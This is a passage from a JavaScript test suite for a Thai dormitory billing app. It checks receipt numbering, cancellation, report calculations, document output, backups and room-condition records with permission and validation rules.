  check('ยกเลิกแล้วเลขถัดไปไม่ย้อนกลับมาใช้เลขเดิม (RI → 000003)', billDocNextNo_('RI', '2025-03'), 'RI202503000003');
  check('ออกแทน: ใบที่ยกเลิกแล้วของการเข้าพักนี้ → สร้างร่างใหม่ได้โดยอ้างเลขเดิม · อ้างเลขที่ไม่ถูกยกเลิก/ไม่มี → ปฏิเสธ', [
    draft(T['111'], 'RI', [L(1000)], { replacesDocNo: 'RI202503000002' }).ok, draft(T['114'], 'RI', [L(1000)], { replacesDocNo: 'RI202503000001' }).ok,
    (r => [r.ok, r.ok && r.data.receipt.replacesDocNo])(draft(T['111'], 'RI', [L(380000, 'ค่าเช่า', 'rent')], { replacesDocNo: 'RI202503000001' }))], [false, false, [true, 'RI202503000001']]);
  const cdr = as('movein.cancel', { id: e1.data.receipt.id, reason: 'ยกเลิกใบ 2' });
  const nd = draft(T['115'], 'RD', [L(100000, 'เงินประกัน', 'deposit')]);
  const cnd = as('movein.cancel', { id: nd.data.receipt.id, reason: 'ร่างไม่ใช้แล้ว' });
  check('ยกเลิกร่างได้ (ไม่มีเลข) · แล้วสร้างร่างใหม่ของการเข้าพักนั้นได้', [cdr.ok, cnd.ok, cnd.data.receipt.docNo, draft(T['115'], 'RD', [L(100000, 'เงินประกัน', 'deposit')]).ok], [true, true, '', true]);

  // ---- รายการ ----
  const ls = as('movein.list', { tenancyId: T['111'] }), lk = as('movein.list', { kind: 'RD', status: 'ออกแล้ว' });
  check('รายการ: กรองตามการเข้าพัก/ชนิด/สถานะ · ค่ากรองผิดถูกปฏิเสธ', [ls.data.receipts.every(r => String(r.tenancyId) === T['111']), ls.data.receipts.length, lk.data.receipts.every(r => r.kind === 'RD' && r.status === 'ออกแล้ว'), as('movein.list', { kind: 'XX' }).ok, as('movein.list', { status: 'อะไร' }).ok], [true, 3, true, false, false]);

  // ---- เลขต่อจาก Horga / ค่าตั้ง / high-water ----
  setSetting_('bill_ri_horga_last', 'RI202504000007');
  insertRow_(SHEETS.HORGA_RECEIPTS, { id: 'HR-T1', docNo: 'RD202504000012' });
  insertRow_(SHEETS.HORGA_RECEIPTS, { id: 'HR-T2', docNo: 'RC202504000030' });
  horgaSeqReset_();
  check('horgaMaxSeq_: แยกตามคำนำหน้า (ไม่ส่ง = RC) · RI ไม่มีข้อมูล = 0', [horgaMaxSeq_('receipts', '2025-04'), horgaMaxSeq_('receipts', '2025-04', 'RC'), horgaMaxSeq_('receipts', '2025-04', 'RD'), horgaMaxSeq_('receipts', '2025-04', 'RI')], [30, 30, 12, 0]);
  check('เลขถัดไป: RI ข้ามค่าตั้ง bill_ri_horga_last · RD ข้ามเลข RD ที่นำเข้า (ไม่ปนกับ RC) · RC ข้ามเฉพาะ RC', [billDocNextNo_('RI', '2025-04'), billDocNextNo_('RD', '2025-04'), billRcNextNo_('2025-04'), billDocNextNo_('RI', '2025-05')],
    ['RI202504000008', 'RD202504000013', 'RC202504000031', 'RI202505000001']);
  setSetting_('bill_rd_horga_last', 'RD202504000040');
  const t114d = draft(T['114'], 'RD', [L(200000, 'เงินประกัน', 'deposit')]);
  const cH = conf(t114d.data.receipt.id, { payDate: '2025-04-05' });
  check('ยืนยัน RD เดือนที่มีค่าตั้ง = ต่อจากค่าตั้ง (000041)', [cH.ok, cH.data.receipt.docNo], [true, 'RD202504000041']);
  props.setProperty('BILL_RI_HW_202506', '9');
  const t116 = draft(T['116'], 'RI', [L(300000, 'ค่าเช่า', 'rent')]);
  const cHw = conf(t116.data.receipt.id, { payDate: '2025-06-02' });
  check('high-water ใน script property กันเลขย้อนแม้ไม่มีแถว (RI → 000010) และขยับเป็น 10', [cHw.data.receipt.docNo, props.getProperty('BILL_RI_HW_202506')], ['RI202506000010', '10']);
  insertRow_(SHEETS.MOVEIN_RECEIPTS, { id: 'MI-full', kind: 'RI', status: 'ยกเลิก', docNo: 'RI202507999999', tenancyId: 'x', room: '118', lines: '[]', history: '[]' });
  const t117 = draft(T['117'], 'RI', [L(300000, 'ค่าเช่า', 'rent')]);
  const cFull = conf(t117.data.receipt.id, { payDate: '2025-07-02' });
  check('เลขเต็ม 999999 → error ชัดเจน · ร่างยังรอชำระ ไม่มีเลข', [cFull.ok, /เต็มแล้ว/.test(cFull.error || ''), findRow_(SHEETS.MOVEIN_RECEIPTS, t117.data.receipt.id).status, findRow_(SHEETS.MOVEIN_RECEIPTS, t117.data.receipt.id).docNo], [false, true, 'รอชำระ', '']);

  // ---- ออกบิล: ข้ามห้องที่เก็บในใบ RI แล้ว (2c ขั้น 2) ----
  const byTn = tid => rows().filter(r => String(r.tenancyId) === tid && r.kind === 'RI' && r.status === 'รอชำระ')[0];
  // ร่าง RI ยังไม่ชำระ: ห้องยังออกบิลได้ (ไม่ข้าม) แค่เตือน · ใบ RI ที่ออกแล้วเท่านั้นที่ข้ามห้อง
  const drD = billInvDraft_('2025-03', ROLE.ADMIN).rooms.filter(x => x.room === '111')[0];
  check('ร่าง RI ยังไม่ชำระ: ห้อง 111 ไม่ถูกข้าม (ไม่มี coveredByRi) · มีคำเตือน "มีร่าง RI ยังไม่ชำระ"', [!!drD.coveredByRi, drD.reasons.indexOf('เก็บในใบ RI แล้ว') < 0, drD.warnings.some(w => /มีร่าง RI ยังไม่ชำระ/.test(w))], [false, true, true]);
  check('ร่าง RI ยังไม่ชำระ: ออกบิล INV ให้ห้องนั้นไม่ถูกปฏิเสธด้วยเหตุ RI', (r => !/เก็บในใบ RI แล้ว/.test((r.data.results[0] || {}).error || ''))(as('billInv.issue', { month: '2025-03', rooms: ['111'], expect: {} })), true);
  const cf111 = conf(byTn(T['111']).id, { payDate: '2025-03-05' });
  check('ยืนยันใบ RI ห้อง 111 (เตรียมทดสอบข้ามห้อง)', cf111.ok, true);
  const dr1 = billInvDraft_('2025-03', ROLE.ADMIN).rooms, r111 = dr1.filter(x => x.room === '111')[0], r112 = dr1.filter(x => x.room === '112')[0];
  check('ร่างบิลเดือน 2025-03: ห้อง 111 มี RI (ร่าง) ของเดือนนั้น → เก็บในใบ RI แล้ว · ไม่นับ "ไม่สมบูรณ์" · ห้องอื่นไม่ถูกข้าม', [r111.reasons, !!r111.coveredByRi, r111.lines.length, r112.coveredByRi || '', billInvDraft_('2025-03', ROLE.ADMIN).summary.coveredRi > 0], [['เก็บในใบ RI แล้ว'], true, 0, '', true]);
  check('เดือนอื่น (2025-04) ห้อง 111 ไม่ถูกข้าม · ค่าไฟเดือนใช้งานของเดือนเข้าพักเก็บในบิลเดือนถัดไปตามปกติ', [billInvDraft_('2025-04', ROLE.ADMIN).rooms.filter(x => x.room === '111')[0].coveredByRi || ''], ['']);
  check('ออกบิล INV ให้ห้องที่เก็บในใบ RI แล้ว → ปฏิเสธ', (r => [r.data.results[0].ok, /เก็บในใบ RI แล้ว/.test(r.data.results[0].error || '')])(as('billInv.issue', { month: '2025-03', rooms: ['111'], expect: {} })), [false, true]);
  as('movein.cancel', { id: cf111.data.receipt.id, reason: 'ทดสอบปลดล็อกห้อง' });
  check('ยกเลิกใบ RI แล้ว ห้องกลับมาออกบิลเดือนนั้นได้ (ไม่ถูกข้าม)', [billInvDraft_('2025-03', ROLE.ADMIN).rooms.filter(x => x.room === '111')[0].coveredByRi || ''], ['']);

  // ---- RI ซ้อน INV ที่ออกแล้ว (แก้ตามผลตรวจขั้น 2) ----
  const tn118 = findRow_(SHEETS.TENANCIES, T['118']), mo118 = String(tn118.moveInDate).slice(0, 7);
  const invSet = st => { const r = findRow_(SHEETS.BILL_INVOICES, 'INV-OVL'); updateRow_(SHEETS.BILL_INVOICES, r._row, Object.assign({}, r, { status: st })); };
  insertRow_(SHEETS.BILL_INVOICES, { id: 'INV-OVL', docNo: 'INV' + mo118.replace('-', '') + '000777', month: mo118, room: String(tn118.room), tenancyId: T['118'], status: 'ออกแล้ว' });
  const ovl = draft(T['118'], 'RI', [L(300000, 'ค่าเช่า', 'rent')]);
  check('บันทึกร่าง RI ที่มีค่าเช่าซ้อน INV ที่ออกแล้วของเดือนเดียวกัน → ปฏิเสธ (บอกให้ยกเลิก INV หรือเอาบรรทัดค่าเช่าออก)', [ovl.ok, /ยกเลิกบิล/.test(ovl.error || ''), /INV\d+000777/.test(ovl.error || '')], [false, true, true]);
  const ovl2 = draft(T['118'], 'RI', [L(20000, 'ค่าบริการอื่น', 'other')]);
  check('RI ที่ไม่มีบรรทัดค่าเช่า/เฟอร์ฯ บันทึกได้แม้มี INV เดือนเดียวกัน', [ovl2.ok], [true]);
  const id2 = ovl2.data.receipt.id;
  invSet('ยกเลิก');
  const ovl3 = as('movein.draft.save', { record: { id: id2, lines: [L(300000, 'ค่าเช่า', 'rent')] }, expectUpdatedAt: fresh(id2) });
  check('INV ที่ยกเลิกแล้วไม่ขวาง RI', [ovl3.ok], [true]);
  invSet('ออกแล้ว');
  const ovl3c = conf(id2);
  check('ยืนยัน RI ที่ค่าเช่าซ้อน INV ที่ออกแล้ว (ออกบิลหลังบันทึกร่าง) → ปฏิเสธ · ร่างยังรอชำระ ไม่มีเลข', [ovl3c.ok, /ยกเลิกบิล/.test(ovl3c.error || ''), findRow_(SHEETS.MOVEIN_RECEIPTS, id2).status, findRow_(SHEETS.MOVEIN_RECEIPTS, id2).docNo], [false, true, 'รอชำระ', '']);
  invSet('ยกเลิก');
  as('movein.cancel', { id: id2, reason: 'ล้างทดสอบ' });
  check('RI ที่ออกแล้วแต่ไม่มีรหัสรายรับ (financeId ว่าง) → เตือน drift ไม่ข้าม', billPayFinanceDriftCalc_([], [], [{ kind: 'RI', status: 'ออกแล้ว', docNo: 'RI202503000051', financeId: '', payDate: '2025-03-10', amountSatang: 100 }]).map(d => d.issue), ['missing']);

  // ---- รายงาน (2c ขั้น 2) ----
  const tagOpts = fieldOptions_(SHEETS.BILL_SERVICES, 'taxTag'), exempt = tagOpts[tagOpts.length - 1];
  const svcs = readRows_(SHEETS.BILL_SERVICES), mv = rows();
  const tx = billReportTaxCalc_('2025', [], [], svcs, 0, [], mv);
  check('ภาษี: RI ที่ออกแล้ว นับเป็นรายได้ (ค่าเช่า = ยกเว้น VAT) ตามเดือนที่รับเงิน · RI ที่ยกเลิกไม่นับ', [tx.months[5].groups[exempt], tx.months[5].total, tx.months[5].vat, tx.months[2].total, tx.full.total], [300000, 300000, 0, 0, 300000]);
  check('ภาษี: RD ไม่นับเป็นรายรับ — แสดงเป็นเงินประกันรับรายเดือน (ออกแล้ว ไม่ยกเลิก)', [tx.depositReceived.total, tx.depositReceived.months[2], tx.depositReceived.months[3], tx.depositReceived.months[5]], [850000, 650000, 200000, 0]);
  const tx2 = billReportTaxCalc_('2025', [], [], svcs, 0, [], [{ kind: 'RI', status: 'ออกแล้ว', payDate: '2025-08-01', lines: JSON.stringify([{ key: 'rent', satang: 300000 }, { key: 'furniture', satang: 50000 }, { key: 'other', satang: 10000 }, { key: 'extra', satang: -2000, taxTag: tagOpts[1] }]) },
    { kind: 'RD', status: 'ออกแล้ว', payDate: '2025-08-02', amountSatang: 100 }, { kind: 'RD', status: 'ยกเลิก', payDate: '2025-08-02', amountSatang: 999 }]);
  check('ภาษี: แบ่งตามบรรทัดของ RI — ค่าเช่า=ยกเว้น · เฟอร์ฯ=ป้ายเฟอร์ฯ · taxTag ของบรรทัดใช้ได้ · บรรทัดอื่น=ไม่ระบุป้าย + เตือน · RD ยกเลิกไม่นับ', [tx2.months[7].groups[exempt], tx2.months[7].groups[tagOpts[0]], tx2.months[7].groups[tagOpts[1]], tx2.months[7].groups[BILL_RPT_UNTAGGED], tx2.months[7].total, tx2.warnings.length > 0, tx2.depositReceived.total], [300000, 50000, -2000, 10000, 358000, true, 100]);
  const finRi = readRows_(SHEETS.FINANCE).filter(f => /^R[CI]\d{12}/.test(String(f.note || '')));
  const cj = billReportCashCalc_('2025-06', finRi, [], mv), ca = billReportCashCalc_('2025-04', finRi, [], mv);
  check('เงินสด: รายรับของ RI อ่านจาก Finance ครั้งเดียว (ไม่นับซ้ำกับใบ) · RD ไม่อยู่ในยอดรับ', [cj.totalIn, cj.days.reduce((n, d) => n + d.items.length, 0), cj.deposits.items.length, ca.totalIn, ca.deposits.total, ca.deposits.items.map(x => x.docNo), ca.deposits.items[0].satang], [300000, 1, 0, 0, 200000, ['RD202504000041'], 200000]);
  const cx1 = billReportCashCalc_('2025-03', [{ id: 'F9', date: '2025-03-10', flow: 'รายรับ', kind: 'รายรับค่าเช่า', amount: 100, note: 'RI202503000099 ห้อง 1' }, { id: 'F8', date: '2025-03-10', flow: 'รายรับ', kind: 'รายรับค่าเช่า', amount: 50, note: 'RI202503000098 ห้อง 2' }], [], [{ kind: 'RI', status: 'ยกเลิก', docNo: 'RI202503000099', financeId: '' }, { kind: 'RI', status: 'ยกเลิก', docNo: 'RI202503000098', financeId: 'F8' }]);
  check('เงินสด: แถวรายรับของ RI ที่ยกเลิกถูกข้าม (ทั้งแบบมี financeId และอ้างเลขในหมายเหตุ) เหมือน RC', [cx1.skippedCancelled, cx1.totalIn, cx1.empty], [2, 0, true]);
  const rt = as('billReport.tax', { year: '2025' }), rc = as('billReport.cash', { month: '2025-04' });
  check('API รายงานส่งหัวข้อเงินประกันรับ (ภาษี/เงินสด)', [rt.ok && rt.data.depositReceived.total, rc.ok && rc.data.deposits.total], [850000, 200000]);
  check('เตือนรายรับของ RI ถูกแก้/ลบนอกระบบ (drift) ตรวจเหมือน RC', billPayFinanceDriftCalc_([], [], [{ status: 'ออกแล้ว', docNo: 'RI202503000050', financeId: 'FX', payDate: '2025-03-10', amountSatang: 100 }]).map(d => d.issue), ['missing']);

  // ---- เอกสาร movein.doc (2c ขั้น 4) ----
  as('billBuilding.save', { values: { bill_name: 'หอพักทดสอบ', bill_tax_id: '0105500000003', bill_signer: 'ผู้รับเงินทดสอบ' } });
  const accD = insertRow_(SHEETS.BILL_ACCOUNTS, { id: 'BA-MIDOC', bank: 'ธนาคารทดสอบ', accountName: 'หอพักทดสอบ', accountNo: '1234566789', promptpayType: 'เบอร์โทร', promptpayId: '0812345678', isDefault: true, hideFromTenant: false });
  const byT = (tid, kind, st) => rows().filter(r => String(r.tenancyId) === tid && r.kind === kind && r.status === st)[0];
  const md = (ids, f) => (f || as)('movein.doc', { ids });
  const zRd = byT(T['112'], 'RD', 'ออกแล้ว'), ccRi = rows().filter(r => r.id === d1id)[0], drRi = draft(T['111'], 'RI', [L(380000, 'ค่าเช่า', 'rent')], { replacesDocNo: 'RI202503000001' }).data.receipt, rdOk = byT(T['111'], 'RD', 'ออกแล้ว'), ccDraft = rows().filter(r => r.status === 'ยกเลิก' && !r.docNo)[0];
  const dz = md([zRd.id]), dc = md([ccRi.id]), dd = md([drRi.id]), dr = md([rdOk.id]);
  check('movein.doc RD ที่ออกแล้ว: ชื่อ "ใบรับเงินประกัน" · เลขที่ · บรรทัดสตางค์ · ไม่มี QR (pay=null) · ผู้รับเงินจากค่าตั้ง', [dr.ok, dr.data.receipts[0].title, dr.data.receipts[0].docNo, dr.data.receipts[0].notice, dr.data.receipts[0].pay, dr.data.receipts[0].lines[0].satang, dr.data.receipts[0].receiver, dr.data.warnings],
    [true, 'ใบรับเงินประกัน', rdOk.docNo, false, null, 350000, 'ผู้รับเงินทดสอบ', []]);
  check('movein.doc RD ยอด 0 + บรรทัดติดลบ: ส่งบรรทัดติดลบตามจริง · ยอด 0 · ข้อความยอดเงิน', [dz.data.receipts[0].amount, dz.data.receipts[0].lines.map(l => l.satang), dz.data.receipts[0].amountText], [0, [300000, -300000], 'ศูนย์บาทถ้วน']);
  check('movein.doc ใบที่ยกเลิกแล้ว (มีเลข): cancelled · เหตุผล · ชื่อ "ใบเสร็จรับเงิน (แรกเข้า)"', [dc.data.receipts[0].cancelled, dc.data.receipts[0].cancelReason, dc.data.receipts[0].docNo, dc.data.receipts[0].title], [true, 'กรอกยอดผิด', 'RI202503000001', 'ใบเสร็จรับเงิน (แรกเข้า)']);
  const nt = dd.data.receipts[0];
  check('movein.doc ร่าง: "ใบแจ้งยอดแรกเข้า" · ไม่มีเลขที่ · QR พร้อมเพย์ตามยอดรวม (ตารางเป็นเลข) · ยอดคงเหลือ = ยอดรวม', [nt.notice, nt.title, nt.docNo, nt.pay.mode, Array.isArray(nt.pay.qr.matrix) && nt.pay.qr.matrix.length > 20, nt.remainingSatang, nt.amount], [true, 'ใบแจ้งยอดแรกเข้า', '', 'promptpay', true, 380000, 380000]);
  check('movein.doc ร่างที่ยกเลิกโดยไม่เคยมีเลข → ข้าม · ไม่พบใบ → ข้าม · ไม่ระบุ/เกิน 100 → ปฏิเสธ', [md([ccDraft.id, 'MI-none']).data.receipts.length, md([ccDraft.id, 'MI-none']).data.skipped.length, md([]).ok, md(Array(101).fill('x')).ok], [0, 2, false, false]);
  check('movein.doc สิทธิ์: ผู้แก้ไขดูได้ · ผู้ดูอย่างเดียวไม่ได้ · ไม่ใช่คำสั่งเขียน/ADMIN', [md([rdOk.id], ed).ok, md([rdOk.id], vw).ok, WRITE_ACTIONS.test('movein.doc'), ADMIN_ONLY_ACTIONS.test('movein.doc'), typeof API_ROUTES['movein.doc']], [true, false, false, false, 'function']);
  deleteRow_(SHEETS.BILL_ACCOUNTS, findRow_(SHEETS.BILL_ACCOUNTS, 'BA-MIDOC')._row, findRow_(SHEETS.BILL_ACCOUNTS, 'BA-MIDOC'));

  // ---- ไฟล์สำรอง ----
  const dump = billBackupDump_();
  check('ไฟล์สำรองบิลมีตาราง MoveInReceipts พร้อมแถว', [Array.isArray(dump.sheets.MoveInReceipts), dump.sheets.MoveInReceipts.length > 5], [true, true]);

  [SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.HORGA_RECEIPTS].forEach(clearSheet_);
  ['bill_ri_horga_last', 'bill_rd_horga_last'].forEach(k => setSetting_(k, ''));
  horgaSeqReset_();
  ['RI', 'RD'].forEach(pf => ['202503', '202504', '202506', '202507'].forEach(m => props.deleteProperty('BILL_' + pf + '_HW_' + m)));
}
onCloudflare_ = _cfHost;


console.log('\n── 2c-5. บันทึกสภาพห้อง RoomConditions · room_asset_items ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const login = u => api('auth.login', { username: u, password: 'TestPass#2026' }).data.session;
  const edS = login('invedit'), vwS = login('rptview');
  const ed = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  const vw = (action, p) => api(action, Object.assign({ _session: vwS }, p || {}));
  [SHEETS.ROOM_CONDITIONS, SHEETS.TENANCIES, SHEETS.TENANTS].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  setSetting_('room_asset_items', '');
  const HORGA16 = ['แอร์', 'เครื่องทำน้ำอุ่น', 'ซิงค์', 'เก้าอี้', 'โต๊ะ', 'ตู้เสื้อผ้า', 'ตู้เย็น 2 ประตู', 'ผ้าม่าน', 'ชั้นวางห้องน้ำ', 'คีย์การ์ดตึก', 'คีย์การ์ดเครื่องซักผ้า', 'กุญแจห้อง', 'รีโมทแอร์', 'เตียง 5 ฟุต', 'เตียง 3.5 ฟุต', 'พัดลมติดผนัง'];
  const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';

  check('RoomConditions อยู่ใน BILL_SHEETS · ไม่ซิงก์ · ช่องครบ', [BILL_SHEETS.indexOf('RoomConditions') >= 0, syncable_('RoomConditions'), ['id', 'tenancyId', 'room', 'phase', 'items', 'recordedAt', 'recordedBy', 'history', 'updatedAt'].every(k => SCHEMA.RoomConditions.some(c => c.key === k))], [true, false, true]);
  check('คำสั่ง roomCond: มีเส้นทางครบ · save = WRITE+MUTATING ไม่ใช่ ADMIN_ONLY · get ไม่ใช่คำสั่งเขียน', [typeof API_ROUTES['roomCond.get'], typeof API_ROUTES['roomCond.save'], WRITE_ACTIONS.test('roomCond.save') && MUTATING_ACTIONS.test('roomCond.save'), ADMIN_ONLY_ACTIONS.test('roomCond.save'), WRITE_ACTIONS.test('roomCond.get')], ['function', 'function', true, false, false]);
  check('ใช้ไม่ได้นอก Cloudflare', (() => { onCloudflare_ = _cfHost; const r = [as('roomCond.get', { tenancyId: 'x' }).ok, as('roomCond.save', { tenancyId: 'x', items: [] }).ok]; onCloudflare_ = () => true; return r; })(), [false, false]);

  // ---- ค่าตั้ง room_asset_items ----
  check('ค่าเริ่มต้น = 16 รายการจาก Horga · ตามลำดับ', roomAssetItems_(), HORGA16);
  const sv = v => as('billBuilding.save', { values: { room_asset_items: v } });
  const s1 = sv('  ตู้เสื้อผ้า \n\nเตียง   5 ฟุต\nตู้เสื้อผ้า\r\nทีวี ');
  check('บันทึกเป็นข้อความหนึ่งบรรทัดต่อรายการ → เก็บเป็น JSON · ตัดช่องว่าง/บรรทัดว่าง/ซ้ำ', [s1.ok, getSetting_('room_asset_items', ''), roomAssetItems_()], [true, JSON.stringify(['ตู้เสื้อผ้า', 'เตียง 5 ฟุต', 'ทีวี']), ['ตู้เสื้อผ้า', 'เตียง 5 ฟุต', 'ทีวี']]);
  check('บันทึกเป็น JSON อาร์เรย์ก็ได้ · ว่าง/JSON เสีย/ไม่ใช่ข้อความ/ชื่อยาวเกิน/เกิน 80 รายการ → ปฏิเสธ · ค่าเดิมไม่เปลี่ยน', [sv('["ก","ข"]').ok, sv('   ').ok, sv('[').ok, sv('[1,2]').ok, sv('x'.repeat(61)).ok, sv(Array.from({ length: 81 }, (_, i) => 'ร' + i).join('\n')).ok, roomAssetItems_()], [true, false, false, false, false, false, ['ก', 'ข']]);
  setSetting_('room_asset_items', '');
  check('ล้างค่า → กลับเป็นค่าเริ่มต้น 16 รายการ', roomAssetItems_().length, 16);
  check('ผู้ดูอย่างเดียวแก้ค่าตั้งนี้ไม่ได้ · ค่าไม่เปลี่ยน', [vw('billBuilding.save', { values: { room_asset_items: 'ก' } }).ok, roomAssetItems_().length], [false, 16]);

  // ---- สร้างการเข้าพัก ----
  const mk = (room, name) => as('tenancy.save', { record: { room: room, tenant: { name: name, phone: '0811110000' }, moveInDate: '2026-12-01', contractStart: '2026-12-01', contractMonths: 12 } }).data.tenancy.id;
  const TA = mk('211', 'ผู้เช่าสภาพห้อง A'), TB = mk('212', 'ผู้เช่าสภาพห้อง B');

  // ---- อ่าน (ยังไม่บันทึก) ----
  const g0 = as('roomCond.get', { tenancyId: TA });
  check('อ่านก่อนบันทึก: ยังไม่บันทึก · รายการ = ค่ากลาง (มี/ดี ทุกอัน) · ชื่อผู้เช่า + หัวเอกสารให้ผู้แก้ไขขึ้นไป · ไม่สร้างแถว', [g0.ok, g0.data.saved, g0.data.record, g0.data.items.length, g0.data.items.every(x => x.present && x.ok && x.photos.length === 0), g0.data.tenant, !!g0.data.header, readRows_(SHEETS.ROOM_CONDITIONS).length], [true, false, null, 16, true, 'ผู้เช่าสภาพห้อง A', true, 0]);
  const gv = vw('roomCond.get', { tenancyId: TA });
  check('ผู้ดูอย่างเดียวอ่านได้ แต่ไม่มีชื่อผู้เช่า/หัวเอกสาร', [gv.ok, gv.data.tenant, gv.data.header, gv.data.items.length], [true, '', null, 16]);
  check('อ่าน: ไม่พบการเข้าพัก/ช่วงผิด → ปฏิเสธ', [as('roomCond.get', { tenancyId: 'TC-none' }).ok, as('roomCond.get', { tenancyId: TA, phase: 'mid' }).ok], [false, false]);

  // ---- บันทึก ----
  const ph1 = saveBillFile_({ dataUrl: PNG }).id, ph2 = saveBillFile_({ dataUrl: PNG }).id;
  const mkItems = (extra) => HORGA16.slice(0, 3).map((l, i) => Object.assign({ label: l, present: true, ok: true, note: '', photos: [] }, i === 0 ? extra || {} : {}));
  const sa = as('roomCond.save', { tenancyId: TA, items: mkItems({ ok: false, note: 'มีรอยขีด', photos: [ph1] }) });
  check('บันทึกครั้งแรก: สร้างแถว (การเข้าพัก+phase in) · เก็บสภาพ/หมายเหตุ/รูป · ห้องมาจากการเข้าพัก', [sa.ok, readRows_(SHEETS.ROOM_CONDITIONS).length, sa.data.record.phase, sa.data.record.room, sa.data.record.items[0].ok, sa.data.record.items[0].note, sa.data.record.items[0].photos, sa.data.record.items.length], [true, 1, 'in', '211', false, 'มีรอยขีด', [ph1], 3]);
  const recA = sa.data.record;
  const g1 = as('roomCond.get', { tenancyId: TA });
  check('อ่านหลังบันทึก: ได้รายการที่บันทึก (ไม่ใช่ค่ากลาง) · saved = true', [g1.data.saved, g1.data.items.length, g1.data.record.id === recA.id], [true, 3, true]);
  const bad = (items, extra) => as('roomCond.save', Object.assign({ tenancyId: TB, items: items }, extra || {}));
  check('ตรวจรายการ: ว่าง · ชื่อซ้ำ · ไม่มีชื่อ · รูป > 5 · รหัสรูปผิดรูปแบบ · รหัสรูปที่ไม่มีอยู่ · รูปซ้ำข้ามรายการ · หมายเหตุยาวเกิน · ช่วงผิด · ไม่พบการเข้าพัก',
    [bad([]).ok, bad([{ label: 'ก' }, { label: 'ก' }]).ok, bad([{ label: '' }]).ok, bad([{ label: 'ก', photos: ['IMG-AAAA', 'IMG-BBBB', 'IMG-CCCC', 'IMG-DDDD', 'IMG-EEEE', 'IMG-FFFF'] }]).ok, bad([{ label: 'ก', photos: ['x y'] }]).ok, bad([{ label: 'ก', photos: ['IMG-NOPE0001'] }]).ok,
      bad([{ label: 'ก', photos: [ph2] }, { label: 'ข', photos: [ph2] }]).ok, bad([{ label: 'ก', note: 'น'.repeat(201) }]).ok, bad([{ label: 'ก' }], { phase: 'mid' }).ok, as('roomCond.save', { tenancyId: 'TC-none', items: [{ label: 'ก' }] }).ok], Array(10).fill(false));
  check('การบันทึกที่ถูกปฏิเสธไม่สร้างแถว/ไม่ทำให้รูปหาย', [readRows_(SHEETS.ROOM_CONDITIONS).length, !!billBlobGet_(ph2)], [1, true]);
  // แก้ไข: ต้องส่ง expectUpdatedAt
  const noExp = as('roomCond.save', { tenancyId: TA, items: mkItems() });
  const stale = as('roomCond.save', { tenancyId: TA, items: mkItems(), expectUpdatedAt: '1999-01-01T00:00:00.000Z' });
  check('แก้บันทึกที่มีอยู่: ไม่ส่ง expectUpdatedAt → ปฏิเสธ · ค่าเก่า → ปฏิเสธ · แถวไม่เปลี่ยน', [noExp.ok, /expectUpdatedAt/.test(noExp.error || ''), stale.ok, /ถูกแก้ไขไปแล้ว/.test(stale.error || ''), findRow_(SHEETS.ROOM_CONDITIONS, recA.id).items.indexOf('มีรอยขีด') >= 0], [false, true, false, true, true]);
  const sb = ed('roomCond.save', { tenancyId: TA, items: mkItems({ photos: [ph2] }), expectUpdatedAt: recA.updatedAt });
  check('ผู้แก้ไขบันทึกทับได้ · ไม่เพิ่มแถว · รูปที่เอาออกถูกลบจากที่เก็บ · รูปใหม่อยู่ · ประวัติเพิ่ม', [sb.ok, readRows_(SHEETS.ROOM_CONDITIONS).length, !!billBlobGet_(ph1), !!billBlobGet_(ph2), JSON.parse(findRow_(SHEETS.ROOM_CONDITIONS, recA.id).history).length], [true, 1, false, true, 2]);
  check('ผู้ดูอย่างเดียวบันทึกไม่ได้', vw('roomCond.save', { tenancyId: TB, items: mkItems() }).ok, false);
  const sOut = as('roomCond.save', { tenancyId: TA, phase: 'out', items: mkItems() });
  check('ช่วง out แยกแถวจาก in (การเข้าพักเดียวกัน)', [sOut.ok, readRows_(SHEETS.ROOM_CONDITIONS).length, as('roomCond.get', { tenancyId: TA, phase: 'out' }).data.record.id !== recA.id], [true, 2, true]);
  const gv2 = vw('roomCond.get', { tenancyId: TA });
  check('ผู้ดูอย่างเดียว: อ่านบันทึกได้ แต่ไม่เห็นรูป/ผู้บันทึก', [gv2.ok, gv2.data.record.items.length, gv2.data.record.items.every(x => x.photos.length === 0), gv2.data.record.recordedBy], [true, 3, true, '']);
  check('การสแกนรูปกำพร้านับรหัสรูปในบันทึกสภาพห้อง (รูปที่ใช้อยู่ไม่ถูกมองว่ากำพร้า)', [billImageRefsAmong_([ph2, 'IMG-ORPHAN9'])[ph2] === true, !!billImageRefsAmong_([ph2, 'IMG-ORPHAN9'])['IMG-ORPHAN9']], [true, false]);
  const dump = billBackupDump_();
  check('ไฟล์สำรองบิลมีตาราง RoomConditions พร้อมแถว', [Array.isArray(dump.sheets.RoomConditions), dump.sheets.RoomConditions.length], [true, 2]);

  [SHEETS.ROOM_CONDITIONS, SHEETS.TENANCIES, SHEETS.TENANTS].forEach(clearSheet_);
  setSetting_('room_asset_items', '');
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
}
onCloudflare_ = _cfHost;

console.log('\n── 2c-3. ตัวช่วยหน้าต่างเข้าพักรายเดือน: movein.prefill · movein.meter.save ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const login = u => api('auth.login', { username: u, password: 'TestPass#2026' }).data.session;
  const edS = login('invedit'), vwS = login('rptview');
  const ed = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  const vw = (action, p) => api(action, Object.assign({ _session: vwS }, p || {}));
  [SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.ROOM_CONDITIONS, SHEETS.BILL_METERS].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  const meterCount = () => readRows_(SHEETS.BILL_METERS).length;

